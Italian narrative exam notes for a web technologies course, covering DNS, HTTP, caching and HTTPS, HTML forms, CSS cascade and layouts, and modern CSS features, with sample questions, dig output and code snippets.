# Appunti Esame — Versione Narrativa

Riscrittura discorsiva di Lezione 1–33 per lo studio da zero: ogni concetto è spiegato a frasi complete, come un testo che accompagna il primo approccio. I blocchi `**Domanda tipica:**` contengono la domanda d'esame e lo schema di risposta da espandere; il codice e le formule sono identici agli appunti originali. La versione telegrafica per il ripasso rapido è in `Appunti_Compatti_Esame_v2.md`.

## Lezione 1 — DNS: Domain Name System

Il DNS (Domain Name System) è il sistema distribuito e gerarchico che traduce i nomi host degli indirizzi IP, organizzando la risoluzione per zone delegate e diffondendo cache in più punti della rete. Non è un singolo server né un database centrale: la sua scala e l'autonomia dei gestori impongono proprio la delega per zona e la memorizzazione locale nei resolver.

**Domanda tipica:** «Cos'è il DNS e perché non è un singolo server?» — Il DNS è un sistema distribuito e gerarchico che traduce nomi host in indirizzi IP usando la delega per zona; non è un server único né un DB centrale perché la scala e l'autonomia impongono delega più cache nel resolver.

Un nome di dominio è composto da etichette lette da destra verso sinistra, ad esempio `host.terzo.secondo.primo`: ogni etichetta non deve superare i 63 caratteri e il nome completo non deve superare i 255. La label della root è vuota, e un solo punto finale la rende esplicita. Quando un nome include la root si parla di FQDN (Fully Qualified Domain Name).

**Domanda tipica:** «Com'è strutturato un nome di dominio?» — Etichette lette da dx a sx (`host.terzo.secondo.primo`), ognuna ≤63 caratteri, nome completo ≤255, label root vuota; FQDN = nome completo fino alla root.

Bisogna distinguere dominio e zona: il dominio è l'albero logico completo, mentre la zona è una porzione con delega, cioè una parte non gestita autorevolmente dal server che la contiene. Un dominio può dividersi in più zone, e ogni zona ha un primary NS autorevole; un sottoalbero delegato diventa così una zona a sé stante.

**Domanda tipica:** «Differenza tra dominio e zona?» — Dominio = albero logico completo; zona = porzione con delega, gestita autorevolmente da un server; un dominio si spezza in più zone, ogni zona ha un primary NS.

Sopra l'albero agiscono tre famiglie di server. I root server sono 13 identità logiche (implementate in anycast con centinaia di istanze); rispondono solo per la root e rinviano ai TLD. I TLD server gestiscono le estensioni (.com, .it, .org…) e le new gTLD; per ogni nome nella loro zona indicano i NS autorevoli. Gli authoritative NS sono i server che detengono la vera mappa nome→IP della zona e rispondono solo alle query per la propria zona.

Il local DNS server, detto resolver, agisce per conto di un client ed è l'unico punto di cache della catena; al suo interno gira il recursor, il processo o istanza che fa da delegatore.

**Domanda tipica:** «Qual è il ruolo del local DNS server?» — Acting per il client, è l'unico punto di cache; il recursor fa da delegatore tra client e server autorevoli, seguendo le deleghe fino alla risposta.

Le query assumono due forme. Una query ricorsiva va dal client al resolver, che fa da delegatore fino in fondo; una query iterativa vede il resolver ricevere riferimenti (NS più glue record) e seguirli da solo. Il caso limite è la glue record: quando il NS indicato è dentro la zona stessa, si allega il suo IP per evitare un ciclo di delega.

**Domanda tipica:** «Differenza tra query ricorsiva e iterativa?» — Ricorsiva: client→resolver, il resolver delega fino in fondo; iterativa: il resolver riceve riferimenti (NS+glue) e li segue da solo; glue quando il NS è dentro la zona.

Le risposte assumono tre esiti principali: NXDOMAIN quando il nome non esiste, NODATA (NOERROR senza record) quando il nome esiste ma manca quel tipo di record, e NOERROR con record quando la risoluzione ha successo. La differenza chiave è che NXDOMAIN significa nome assente, mentre NODATA significa nome presente ma tipo assente.

> ```bash
> ;; ->>HEADER<<- opcode: QUERY, status: NXDOMAIN
> ;webtechnologies.unina.it.        IN      A
> ```

> ```bash
> $ dig www.docenti.unina.it A     → NOERROR, A 143.225.212.48
> $ dig docenti.unina.it A         → NOERROR, nessuna ANSWER SECTION
> ```

I tipi di record più importanti sono: A (IPv4), AAAA (l'equivalente IPv6 di A), CNAME (alias verso un altro nome, non verso un IP), NS (delega di zona), MX, TXT, PTR e SOA. Un CNAME non può coesistere con altri tipi sullo stesso nome, eccezione fatta per DNSSEC.

**Domanda tipica:** «NXDOMAIN o NODATA?» — NXDOMAIN = nome inesistente nell'albero; NODATA (NOERROR senza answer) = nome presente ma quel tipo manca; NOERROR con record = risposta positiva.

Ogni record RR porta un TTL: resolver e client lo memorizzano fino a scadenza, e una cold cache obbliga a una catena completa di query. Per esplorare tutto questo si usa `dig`: `dig nome` per la risoluzione, `dig +trace` per seguire le deleghe, `dig @server tipo nome` per interrogare un server specifico; l'output mostra TTL e flag, dove `aa` indica una risposta autorevole.

> ```bash
> $ dig @8.8.8.8 squids.unina.it. +trace
> ```

> ```bash
> .                    87203   IN      NS      h.root-servers.net.
> it.                  172800  IN      NS      m.dns.it.
> unina.it.            3600    IN      NS      dscna2.unina.it.
> squids.unina.it.     1800    IN      A       143.225.131.206
> ```

**Domanda tipica (NXDOMAIN vs NODATA; ricorsiva/iterativa):** «NXDOMAIN significa che il nome non esiste nell'albero DNS; NODATA (NOERROR senza answer) significa che il nome esiste ma non ha record di quel tipo. La query dal client al resolver è ricorsiva; dal resolver ai server gerarchici è iterativa: ogni server risponde o con il record o con una delega (NS + glue se dentro zona), fino all'autorevole.»

## Lezione 2 — HTTP: The Hypertext Transfer Protocol

HTTP è il protocollo request/response che viaggia su TCP e definisce la sintassi dei messaggi e la loro semantica. È stateless: il protocollo non mantiene lo stato tra le richieste, ognuna delle quali è autonoma; lo stato applicativo va gestito fuori dal protocollo, ad esempio con sessioni, token o l'idempotenza dei metodi.

**Domanda tipica:** «HTTP è stateless: cosa significa?» — Ogni request è autonoma, il protocollo non conserva stato tra richieste; lo stato applicativo va gestito fuori (sessioni, token, idempotenza dei metodi).

Un URL ha la forma `schema://host:porta/percorso?query#frammento`. Le porte di default sono 80 per HTTP e 443 per HTTPS. Il frammento non viene inviato al server; un URL relativo viene risolto contro l'URL base del documento.

**Domanda tipica:** «Componenti di un URL e porte di default?» — schema://host:porta/percorso?query#frammento; porte default 80 (HTTP)/443 (HTTPS); il frammento non è inviato al server; URL relativo risolto contro la base.

L'header Host è obbligatorio dal 1.1: porta il dominio richiesto e permette il virtual hosting, cioè più siti sullo stesso IP e porta. Senza Host il server deve rispondere 400.

**Domanda tipica:** «Perché l'header Host è obbligatorio?» — Dal 1.1 porta il dominio richiesto e abilita il virtual hosting (più siti su stesso IP/porta); senza Host il server deve rispondere 400.

HTTP è usato anche come protocollo di trasferimento di risorse: il web è fatto di risorse identificate da URL. A livello locale, il file `/etc/hosts` fornisce una mappatura statica nome→IP con precedenza sulla risoluzione esterna, ed è usato per debug e esperimenti.

I metodi si classificano per sicurezza e idempotenza. Un metodo è safe se non ha effetto collaterale: GET, HEAD, OPTIONS. È idempotente se riapplicato più volte produce lo stesso stato: GET, HEAD, PUT, DELETE, OPTIONS; POST no. Il caso limite è che PUT identico più volte dà lo stesso risultato, mentre POST ripetuto no.

**Domanda tipica:** «Quali metodi sono safe e idempotenti?» — Safe (nessun effetto collaterale): GET, HEAD, OPTIONS; idempotenti (n volte = stesso stato): GET, HEAD, PUT, DELETE, OPTIONS; POST no → per evitare duplicati usare PUT/DELETE.

I codici di stato si raggruppano in cinque classi: 1xx informative, 2xx di successo (200, 201, 204), 3xx di redirection (301, 302, 304, 307), 4xx di errore del client (400, 401, 403, 404, 405), 5xx di errore del server (500, 502, 503). Tra i 3xx: 301 è permanente, 302 temporanea, 304 Not Modified per la cache, 307 temporanea con lo stesso metodo.

Un messaggio di richiesta è composto da request line, header e un body opzionale; una risposta da status line, header e body.

> ```http
> HTTP/1.1 200 OK
> Content-Type: text/plain
> Content-Length: 153
> ```

**Domanda tipica (idempotenza/safe):** «Un metodo è safe se non modifica lo stato sul server (GET, HEAD, OPTIONS); idempotente se n volte la stessa request produce lo stesso stato (PUT, DELETE sì; POST no). Perché conti/azioni non duplicate si usano PUT/DELETE o chiavi idempotenti, mai POST ripetuto.»

## Lezione 3 — HTTP Rappresentazioni, Efficienza e Sicurezza

Nella content negotiation il server sceglie la rappresentazione tra quelle disponibili in base agli header del client: Accept, Accept-Language, Accept-Encoding, Accept-Charset. In risposta, l'header Vary elenca gli header considerati; senza Vary una cache potrebbe servire la versione sbagliata.

**Domanda tipica:** «Come funziona la content negotiation?» — Il client dichiara Accept, Accept-Language, Accept-Encoding, Accept-Charset; il server sceglie tra le rappresentazioni disponibili; Vary elenca gli header considerati, senza Vary la cache può servire la versione sbagliata.

> ```http
> GET /sections/wisdom.txt HTTP/1.1
> Host: book-of-programming.local
> Accept: text/plain
> Accept-Language: en, it;q=0.9, fr;q=0.8
> Accept-Encoding: gzip, deflate, br
> Accept-Charset: utf-8, iso-8859-1;q=0.7, *;q=0.7
> ```

> ```http
> HTTP/1.1 200 OK
> Content-Type: text/plain
> Content-Language: it
> Content-Encoding: br
> Content-Charset: utf-8
> 
> Contenuto in italiano.
> ```

Cache-Control esprime le direttive di caching: max-age fissa la freschezza in secondi, s-maxage vale per le cache condivise, no-cache impone di ricontrollare sempre (anche da cache), no-store vieta di salvare mai, più must-revalidate, public/private e immutable. La distinzione fondamentale è che no-cache permette la memorizzazione ma forza la revalidazione, mentre no-store la vieta del tutto.

**Domanda tipica:** «Differenza tra no-cache e no-store?» — no-cache: memorizza ma forza la revalidazione a ogni uso; no-store: vieta ogni memorizzazione; max-age fissa la freschezza in secondi, s-maxage vale per le cache condivise.

```http
HTTP/1.1 200 OK
Date: Thu, 13 Aug 2026 08:00:00 GMT
Cache-Control: public, max-age=300 
```

I validatori permettono la revalidazione: Last-Modified/If-Modified-Since lavorano sulla data, ETag/If-None-Match su un identificatore (forte o debole). Quando la risorsa è identica il server risponde 304 Not Modified senza body e il client riusa la copia in cache. Quando disponibile, ETag vince su Last-Modified.

```http
ETag: "article-v7"  
Last-Modified: Thu, 13 Aug 2026 08:15:00 GMT 
```

HTTPS è HTTP sopra TLS e garantisce tre proprietà: confidentialità tramite crittografia, integrità tramite MAC, autenticazione tramite certificato X.509 emesso da una CA. L'handshake comprende negoziazione del cipher, verifica del certificato e derivazione della chiave di sessione. Il caso limite è il downgrading e gli attacchi MITM quando il certificato non viene verificato.

**Domanda tipica:** «Quali proprietà garantisce HTTPS?» — Confidentialità (crittografia), integrità (MAC), autenticazione (certificato X.509 verificato su CA); handshake: negoziazione cipher, verifica certificato, chiave di sessione; senza verifica del certificato si apre il MITM.

La head-of-line blocking consiste nel fatto che, in HTTP/1.1, una risposta bloccata blocca l'intera pipeline. HTTP/2 la risolve a livello di frame e multipli stream, ma la HoL resta a livello TCP. HTTP/3 su QUIC/UDP la elimina del tutto: ogni stream è indipendente.

**Domanda tipica:** «Cos'è la HoL blocking e come la risolve HTTP/3?» — In HTTP/1.1 una risposta bloccata blocca la pipeline; HTTP/2 la sposta a livello TCP (frame multiplex ma ordine TCP unico); HTTP/3/QUIC su UDP dà stream indipendenti, zero HoL.

HTTP/2 è binario, con multiplexing, header compression (HPACK) e server push, ma non cambia la semantica. HTTP/3 usa QUIC/UDP, connessione in 0-RTT, TLS integrato e stream indipendenti.

**Domanda tipica (caching/validatori):** «La cache usa Cache-Control: max-age per la freschezza; se scaduto revalida con If-None-Match (ETag) o If-Modified-Since; il server risponde 304 se la risorsa è identica, il client riusa la copia locale. no-cache forza la revalidazione, no-store vieta la memorizzazione.»

## Lezione 4 — HTML: Hypertext Markup Language

Un documento HTML minimo è composto da `<!DOCTYPE html>`, `<html>`, `<head>` (con meta, title, link) e `<body>`; il titolo del documento sta in `<title>`, non in un heading.

**Domanda tipica:** «Componenti minimi di un documento HTML?» — <!DOCTYPE html>, <html>, <head> (meta, title, link), <body>; il titolo del documento sta in <title>, non in un heading.

La sintassi di un elemento è `<tag attr="val">contenuto</tag>`. Gli elementi vuoti (br, img, input) non hanno tag di chiusura; gli attributi booleani (disabled) valgono true quando sono presenti. Come caso limite, con attributi duplicati vince il primo.

**Domanda tipica:** «Sintassi di un elemento e casi limite?» — <tag attr="val">contenuto</tag>; elementi vuoti (br, img, input) senza closing; attributi booleani (disabled) presenti = true; attributi duplicati → vince il primo.

> ```html
> <tagName attr1="value" attr2> ... <\tagName>
> ```

Un link si scrive con `<a href>`: un href relativo viene risolto contro il documento base; si supportano `#frammento` (che non viene inviato), `mailto:` e target per la finestra di destinazione.

**Domanda tipica:** «Come si risolve un href relativo?» — Contro l'URL base del documento; supporta #frammento (scroll, non inviato), mailto:, target per la finestra di destinazione.

Le tabelle usano table, tr, th/td, thead/tbody/tfoot, colspan/rowspan e caption, con header dotati di scope. Le liste sono ul/ol/li e dl/dt/dd, annidabili. Le entità — `&amp;` `&lt;` `&gt;` `&quot;` `&nbsp;` — servono per i caratteri reserved.

L'immagine si scrive `<img src alt>`: l'attributo alt è il testo alternativo obbligatorio per accessibilità e SEO quando l'immagine non è visibile; srcset e picture danno risoluzioni multiple, e `<picture><source media>` per l'art direction.

**Domanda tipica:** «A cosa serve l'attributo alt?» — Testo alternativo obbligatorio per accessibilità (screen reader) e SEO quando l'immagine non è visibile; srcset/picture danno più risoluzioni, <source media> per art direction.

Un form si dichiara con `<form method action>`. GET mette i dati nell'URL (bookmarkizzabile, con limite di lunghezza), POST nel body; method e enctype definiscono la codifica.

**Domanda tipica:** «GET o POST per la submission?» — GET mette i dati nell'URL (bookmarkizzabile, limite di lunghezza, idempotente); POST nel body (nessun limite, per dati che modificano stato); method e enctype definiscono la codifica.

```html
<form action="/handler.html" method="GET">
Message: <input type="text" name="msg"><br>
Number: <input type="number" name="num"><br>
<input type="submit">
</form>
```

In una submission.contribuiscono solo i controllanti "successful": non lo sono i disabled, gli input non visibili, le radio/checkbox non selezionati e il submit non attivato; un campo senza nome non viene inviato.

**Domanda tipica (successful controls):** «In una submission solo i controllanti successful contribuiscono: un campo è successful se è enabled, non hidden, ha nome, ed è selezionato se radio/checkbox. disabled, campi senza name e select non selezionati non arrivano al server.»

Nell'URL encoding gli spazi diventano `%20` o `+`, i caratteri reserved sono percent-encoded, e per i dati utente si usa encodeURIComponent; senza encoding i caratteri reserved verrebbero interpretati come sintassi.

**Domanda tipica:** «Come si codificano i dati in un URL?» — Spazi → %20 o +, caratteri reserved percent-encoded; encodeURIComponent per dati utente; senza encoding i caratteri reserved si interpretano come sintassi.

La validazione usa required, pattern, type=email/number e min/max, ed è obbligatoria sia client-side che server-side. I tag semantici — header, nav, main, article, section, aside, footer, figure — strutturano il significato del documento, non solo l'aspetto, e migliorano accessibilità, SEO e leggibilità.

**Domanda tipica:** «Perché usare i tag semantici?» — header, nav, main, article, section, aside, footer descrivono il significato della struttura, non solo l'aspetto; migliorano accessibilità, SEO e leggibilità del documento.

Il tag soup è markup malformato o non chiuso: il parser HTML ha error recovery e lo corregge, ma lo standard exige bilanciamento e legittimità, e si verifica con tool di lint o validator.

**Domanda tipica:** «Cos'è il tag soup?» — Markup malformato o non chiuso; il parser HTML ha error recovery e corregge, ma lo standard exige bilanciamento e legittimità; si verifica con lint/validator.

## Lezione 5 — CSS: Cascading Style Sheets

CSS separa la presentazione dalla struttura e applica regole agli elementi tramite selettori, su tre livelli: user agent styles, author e user. Una regola ha la forma:

```css
selector {
    property: value;
    property: value;
}
```

Il CSS può essereincluso in tre modi: `<link rel=stylesheet>` esterno, `<style>` interno, o attributo `style` inline. Lo stile inline vince su regole esterne non-important.

**Domanda tipica:** «Come si include CSS in una pagina?» — Tre modi: <link rel=stylesheet> esterno, <style> interno, attributo style inline; lo stile inline vince su regole esterne non-important.

```html
<em style="color: fuchsia; font-weight: bold;">inline style</em>
```

I selettori semplici sono: tipo (`p`), classe (`.c`), id (`#i`), universal (`*`) e gruppo con virgola. I selettori composti, come `.a.b#c`, rappresentano intersezioni. Esistono anche selettori di attributo:

```css
[for] { background: yellow; }        /* tutti gli elementi con attributo for */
[type='number'] { background: cyan; } /* tutti gli elementi con type=number */
```

```css
[href^='https'] { color: red; }  /* inizia con https */
[href$='.it/']  { color: green; } /* termina con .it/ */
```

**Domanda tipica:** «Cosa seleziona .a.b#c?» — Intersezione: elementi con entrambe le classi e quell'id; il gruppo con virgola è unione di selettori; * seleziona tutto ma non conta per la specificità.

I combinatori sono quattro: discendente (spazio), figlio (`>`), fratello adiacente (`+`), fratelli generali (`~`).

**Domanda tipica:** «Differenza tra combinatore e figlio?» — Spazio = discendente a qualunque profondità; > = figlio diretto; + = fratello adiacente; ~ = fratelli generali successivi.

```css
section em { color: teal; }        /* discendente */
main > em  { color: teal; }         /* figlio diretto */
.master + li { color: red; }        /* fratello adiacente */
.master ~ li.disciple { color: red; } /* fratelli successivi */
```

Le pseudo-classi (:hover, :focus, :nth-child(n), :not(), :has(), :first-child) e i pseudo-elementi (::before, ::after, ::first-line) estendono la selezione. :has() è il selettor relativo: un elemento vince se ha un discendente che soddisfa l'argomento. Per :not() la specificità non conta l'argomento del selettore ma sì per l'argomento interno.

**Domanda tipica:** «Cosa fanno :has() e :not()?» — :has() è il selettor relativo: un elemento vince se ha un discendente che soddisfa l'argomento; :not() esclude gli elementi che matchano, la specificità tiene conto dell'argomento interno.

```css
em:last-of-type { color: red; }
li:nth-child(even) { color: red; }
li:nth-child(odd)  { color: blue; }
```

```css
p::first-letter { font-weight: bold; }
.narrator::before {
    content: "Narrator >> ";
    font-weight: bold;
}
```

La cascata risolve i conflitti per origine, specificità, ordine (l'ultima regola vince) e !important, che sta sopra tutto per origine. Un !important nel CSS autore vince su uno stile inline non-important.

**Domanda tipica:** «Come si risolve un conflitto in cascata?» — Ordine: !important, poi specificità (terna A,B,C), poi ordine di apparizione (ultima vince); a parità di tutto vale l'ultima regola; le proprietà ereditate non prendono parte alla cascata.

```mermaid
flowchart LR
  A["Proprietà in conflitto"] --> B1{Stesso bucket origine/importanza?}
  B1 -- "No" --> B1w["Vince il bucket più specifico"]
  B1 -- "Sì" --> B2{Stesso layer?}
  B2 -- "No" --> B2w["Vince il layer più specifico"]
  B2 -- "Sì" --> B3{Stessa specificità?}
  B3 -- "No" --> B3w["Vince il selettore più specifico"]
  B3 -- "Sì" --> B4["Vince l'ultima regola apparsa"]
```

```css
h1 { color: red !important; }
```

```css
h1 { color: red; }
h1 { color: blue; } /* vince blue */
```

La specificità è una terna (A,B,C): A conta gli id (#id), B conta classi, attributi e pseudo-classi, C conta tipi e pseudo-elementi; il selettore universal * non conta. `:is()` prende la massima specificità tra gli argomenti, `:where()` vale sempre (0,0,0).

**Domanda tipica (cascata/specificità):** «Il conflitto si risolve: prima !important, poi specificità (terna A,B,C: id > classe/pseudo-classe/attr > tipo), poi ordine di apparizione; a parità tutto vale l'ultima regola. :is() prende la max specificità degli argomenti, :where() è sempre zero.»

Alcune proprietà (color, font) si ereditano, altre no (border, margin); `inherit` forza l'ereditarietà.

```css
p {
    font-family: sans-serif;
    color: red;
}
/* l'elemento <em> dentro <p> eredita color e font-family */
```

Quanto alle unità di misura relative, em vale il font-size dell'elemento (o del contesto per padding/margin), rem il font-size della root (html); rem è più stabile per un layout coerente.

## Lezione 6 — CSS: Layouts, Responsive Design

Le unità sono absolute (px, cm) o relative (em, rem, %, vw/vh, ch); clamp(min, pref, max) produce valori fluidi limitati. La differenza em/rem è che rem è indipendente dal contesto.

**Domanda tipica:** «em o rem per dimensionare?» — rem è relativo al font-size root (html), indipendente dal contesto; em dipende dal font-size dell'elemento (o del contesto per margin/padding); per layout coerente si preferisce rem.

```css
div {
    width: 2.54cm;  /* centimetri */
    height: 1in;    /* pollici */
    border: 2mm solid black; /* millimetri */
    font-size: 24px; /* pixel */
}
```

```css
.b { width: 50%; height: 50%; } /* 50% del padre */
```

```css
p { font-size: 1.5rem; }
span { font-size: 1.5em; }
```

```css
div { height: 50vh; }
.b { width: 50vw; font-size: 10vw; }
```

Il box model è fatto di content, padding, border e margin. `box-sizing: border-box` include padding e border nella width; i margin verticali tra fratelli adiacenti collassano nel maggiore.

**Domanda tipica:** «Componenti del box model ed effect di border-box?» — content, padding, border, margin; box-sizing: border-box include padding/border nella width; i margin verticali tra fratelli adiacenti collassano nel maggiore.

> ```mermaid
> flowchart LR
>     subgraph margin["Margin (spazio attorno)"]
>         subgraph border["Border (confine)"]
>             subgraph padding["Padding (spaziatura interna)"]
>                 content["Content box (figli dell'elemento)"]
>             end
>         end
>     end
> ```

Nel flow/layout normale i blocchi stanno in colonna e gli inline in riga; display accetta block, inline, inline-block e none.

```css
em { display: inline-block; width: 50px; height: 50px; }
```

Float fa fluttuare un elemento a sinistra o destra e il testo lo circonda; il clearfix serve a contenere i figli fluttuanti, ed è spesso sostituito da flex.

**Domanda tipica:** «Cosa fa float e perché il clearfix?» — L'elemento fluttuante a sinistra/destra e il testo lo circonda; i figli fluttuanti escono dal flusso del contenitore, il clearfix (clear) li rimette dentro.

```css
img { float: left; margin-right: 1rem; }
p+p { clear: both; }
```

Position accetta static, relative (spostamento dal flusso), absolute (via dal flusso, relativa a un ancestor positioned), fixed (rispetto al viewport) e sticky (relative fino a una soglia, poi fixed). Sticky richiede top/bottom e un ancestor con overflow visibile.

**Domanda tipica:** «Valori di position e comportamento?» — static (flusso), relative (spostamento dal flusso, occupa comunque il posto), absolute (via dal flusso, relativa all'ancestor positioned), fixed (rispetto al viewport), sticky (relative fino a soglia top/bottom, poi fixed).

```mermaid
flowchart TD
    static["static<br/>normal flow"] --> relative["relative<br/>rispetto alla posizione normale"]
    static --> absolute["absolute<br/>rispetto all'antenato posizionato"]
    static --> fixed["fixed<br />rispetto al viewport"]
    static --> sticky["sticky<br/>relative → fixed a soglia"]
```

```css
nav { position: sticky; top: 0px; }
a  { position: fixed; bottom: 2rem; right: 2rem; }
```

Flexbox lavora su un container flex con asse principale e trasversale: justify-content agisce sull'asse principale, align-items su quello trasversale, più flex-direction, wrap e gap; sugli item agiscono flex-grow, flex-shrink e flex-basis, dove `flex: 1` equivale a grow 1, shrink 1, basis 0.

**Domanda tipica (flex/sticky):** «Flexbox distribuisce su un asse: justify-content agisce sull'asse principale, align-items su quello trasversale; con flex-direction: column gli assi si invertono. sticky combina relative e fixed: l'elemento scorre finché non raggiunge top/bottom, poi si blocca; richiede un ancestor scrollabile e none dei valori auto.»

```mermaid
flowchart LR
    subgraph container["flex container"]
        direction LR
        item1["flex item"] --- item2["flex item"] --- item3["flex item"]
    end
    main["main axis (flex-direction: row)"] -.- container
    cross["cross axis (ortogonale)"] -.- container
```

```css
.container {
    display: flex;
    justify-content: space-around;
    align-items: center;
}
```

Grid offre un layout bidimensionale con grid-template-columns/rows, grid-area e span.

```css
.container {
    display: grid;
    grid-template-columns: 1fr 100px;
    grid-template-rows: 20px 50px 100px;
    gap: 10px;
}
```

```css
body {
    display: grid;
    grid-template-columns: 70vw 1fr;
    grid-template-areas:
      "header header"
      "navbar navbar"
      "main sidebar"
      "footer footer";
}
header { grid-area: header; }
aside  { grid-area: sidebar; }
```

Le media queries si scrivono `@media (max-width: 768px) { … }` e definiscono breakpoint per dispositivo; l'approccio mobile-first parte dalle regole base per mobile e usa min-width per il desktop.

**Domanda tipica:** «Sintassi e uso di una media query?» — @media (condizione) { regole }; es. max-width per breakpoint; mobile-first = regole base per mobile + min-width per desktop; media_type omesso = all.

```css
@media print {
    body { color: black; background: transparent; }
}
```

```css
@media screen and (orientation: landscape) { /* ... */ }
@media (min-width: 768px) { /* ... */ }
```

Il responsive design unisce layout fluido, immagini flessibili e media queries. Il viewport meta tag `<meta name="viewport" content="width=device-width, initial-scale=1">` è necessario su mobile, altrimenti il browser rende in un virtual viewport e fa zoom out di default.

**Domanda tipica:** «A cosa serve il viewport meta tag?» — Senza, il mobile renderizza in un virtual viewport ~980px e scala la pagina giù; <meta name=viewport content="width=device-width, initial-scale=1"> usa la larghezza reale del device; layout fluido + immagini flessibili + media queries.

```html
<meta name="viewport" content="width=device-width, initial-scale=1">
```

```css
@media (max-width: 800px) { main { width: 400px; } }
@media (min-width: 800px) { main { width: 500px; } }
```

```css
body { display: flex; flex-wrap: wrap; }
@media (min-width: 768px) { main { width: 70%; } aside { width: 20%; } }
img { width: 20%; min-width: 100px; }
```

```mermaid
timeline
    title Storia dei layout web
    1990s : Fixed-width (640px)
    2000s : Liquid layouts (percentuali)
    2006 : Siti separati mobile (UA sniffing)
    2009 : Adaptive layouts (media queries + fixed)
    2010 : Responsive design (media queries + liquid)
```

```mermaid
flowchart LR
    p["Pagina (larghezza qualunque)"] --> v["Render nel virtual viewport (980px)"]
    v --> s["Scale-down alla larghezza del device"]
```

# Appunti narrativi — Lezioni 7–12 (TecWeb)

Versione narrativa di s2.md: ogni concetto è spiegato a frasi complete, come un libro di testo che accompagna lo studente per la prima volta, nell'ordine originale delle lezioni e dei concetti. Tutti i blocchi di codice, le formule, i termini tecnici, i valori numerici e le condizioni sono conservati identici; ogni `Domanda tipica:` è riportata in prosa compatta.

## Lezione 7 — Modern and Adaptive CSS

### Modern CSS come layer sopra CSS3

Il Modern CSS è il layer di specifiche che si posa sopra il CSS3. Evolve più lentamente di JavaScript e per questo le sue feature sono supportate da tutti i browser moderni: non c'è bisogno di attese lunghe o di polyfill per le funzionalità dasar.

**Domanda tipica:** Che cosa significa che il Modern CSS è un layer sopra CSS3 e perché evolve più lentamente di JavaScript? Risposta: le feature moderne (custom properties, `:is()`, container queries) sono standard retroattivi e browser-agnostic, non rompono il CSS esistente.

### Cascade e Specificity (ripasso rapido, già Lezione 4)

Prima di addentrarsi nei selettori moderni serve ricordare la cascata, già vista in Lezione 4: uno stile più specifico batte uno meno specifico (specifico batte classe batte elemento), `!important` vince su tutto, a parità di specificità vince la regola dichiarata per ultima, e le proprietà ereditabili si propagano dai genitori ai figli. Questo è il prerequisito diretto delle domande su `:is()`/`:where()`, perché è la specificità a decidere quale regola si applica a un elemento.

**Domanda tipica:** Assegna l'ordine di vittoria tra elemento, classe, selettore ID e `!important`; cosa vince a parità di specificità? Risposta: è la base per prevedere quale regola si applica a un elemento: `!important` vince su tutto, poi id, poi classe, poi elemento; a parità di specificità vince l'ultimo dichiarato.

### Pseudo-classi funzionali: `:is()`, `:where()`, `:not()`, `:has()`

Le pseudo-classi funzionali accettano liste di selettori al posto di uno solo. `:is(sel...)` ha la specificità del selettore più specifico tra quelli passati: raggruppa selettori senza perdere forza in cascade. `:where(sel...)` ha specificità sempre 0: è la versione "debole", utile per stili di base facili da sovrascrivere. `:not(sel...)` ha la specificità del suo argomento. In più `:has()` è il selettore relativo: seleziona un elemento in base ai suoi discendenti o ai suoi fratelli.

```css
:is(header, main, footer) a em { color: red; }
button:is(:hover, :focus, :active) { color: red; }
```

```css
ol:has(.active) { background-color: lightgray; }
li:has(+ .selected) { color: red; }
```

**Domanda tipica:** Confronta `:is()` e `:where()` in termini di specificità e di effetto su una regola con più selettori; quando conviene usare l'uno o l'altro? Risposta: `:where()` azzera la specificità, quindi è utile per stili di base facili da sovrascrivere; `:is()` mantiene la specificità del più forte dei suoi argomenti, quindi conviene per raggruppare selettori senza perdere forza in cascade.

### Custom properties

Le custom properties si dichiarano con la sintassi `--nome: valore`, in `:root` o in qualunque selettore, e si leggono con `var(--nome)`. Sono dinamiche: si possono riassegnare da JavaScript, modificarle al hover/focus e participatesono alla cascata (un selettore più specifico le riassegna solo per i suoi discendenti). A differenza delle variabili di un preprocessor, queste vivono nel DOM e sono visibili a runtime.

**Domanda tipica:** Che differenza c'è tra una custom property e una variabile di un preprocessor, e perché si dice dinamiche e cascaded? Risposta: le custom property vive nel DOM, è riassegnabile da JS e partecipa alla cascata/endità.

```css
:root {
  --primary-color: #663399;
}
h1 { color: var(--primary-color); }
```

```css
:root { --accent: #cfa2fb; }
button { background: var(--accent); }
.warning { --accent: orangered; }
```

### `var()` con fallback

La funzione `var(--x, 10px)` accetta un secondo argomento: se la variabile non è definita, viene usato il fallback. È una rete di sicurezza contro variabili mancanti.

```css
.notice { color: var(--notice-color, darkred); }
```

### `@property`

La regola `@property` registra una custom property dichiarandone `syntax`, `inherits` e `initial-value`. Senza registrazione la property è una stringa opaca, non tipizzata né animabile; con la registrazione si abilitano transizioni e animazioni sulla property e se ne può definire il tipo (ad esempio `<angle>`).

**Domanda tipica:** A cosa servono syntax, inherits e initial-value in @property e quale limite delle custom properties abbattono? Risposta: senza registrazione la property è una stringa opaca, non tipizzata né animabile; `@property` la tipizza e la rende animabile.

```css
@property --accent {
  syntax: "<color>";
  inherits: false;
  initial-value: teal;
}
```

### Funzioni matematiche CSS

CSS ha funzioni matematiche native: `calc()` per somme e resti tra unità diverse, `min()` e `max()` per scegliete il minore/maggiore tra valori, e `clamp(min, val, max)` per confinare un valore tra un minimo e un massimo. `clamp()` è la base del fluid typography e dello spacing fluido: la dimensione cresce con il valore centrale ma non scende sotto il minimo né supera il massimo, il tutto senza media query.

**Domanda tipica:** Differenza tra clamp(min, val, max), min() e max(); scrivi un esempio di fluid typography con clamp(). Risposta: `clamp()` è la base di tipografia/spaziature fluide senza media query: sceglie il valore centrale confinato tra min e max.

```css
.item { width: calc(100% - 20px); margin: auto; }
```

### Unità viewport dinamiche

Esistono tre unità di altezza relative al viewport: `svh` (small viewport height), `lvh` (large viewport height) e `dvh` (dynamic viewport height). `dvh` reagisce alle barre del browser mobile, che appaiono e scompaiono durante lo scroll, evitando i salti di layout delle unità fisse.

### Container queries

Le container queries spostano l'adattamento dal viewport al contenitore: si dichiara `container-type: inline-size` su un genitore e sui figli si scrivono regole `@container (condizione)` che rispondono alle dimensioni del container, non della finestra. Rispetto alle media query, il contesto è il componente, non la finestra: un componente riutilizzabile si adatta allo spazio che il layout gli dà.

```css
aside { container-type: inline-size; }
@container (max-width: 300px) {
  .card { background-color: lightgreen; }
  .card :is(h2, p) { font-size: 1em; }
}
```

**Domanda tipica:** Descrivi la sintassi di una container query e spiega perché risolve il limite delle media query per componenti riutilizzabili. Risposta: un componente deve adattarsi allo spazio che il layout gli dà, non alla larghezza della finestra; per questo serve `container-type` sul genitore e `@container` sui figli.

### `gap` in flex e grid

La proprietà `gap` crea spaziatura tra gli elementi di un flex o di una grid senza usare margin; si può controllare per asse con `row-gap` e `column-gap`.

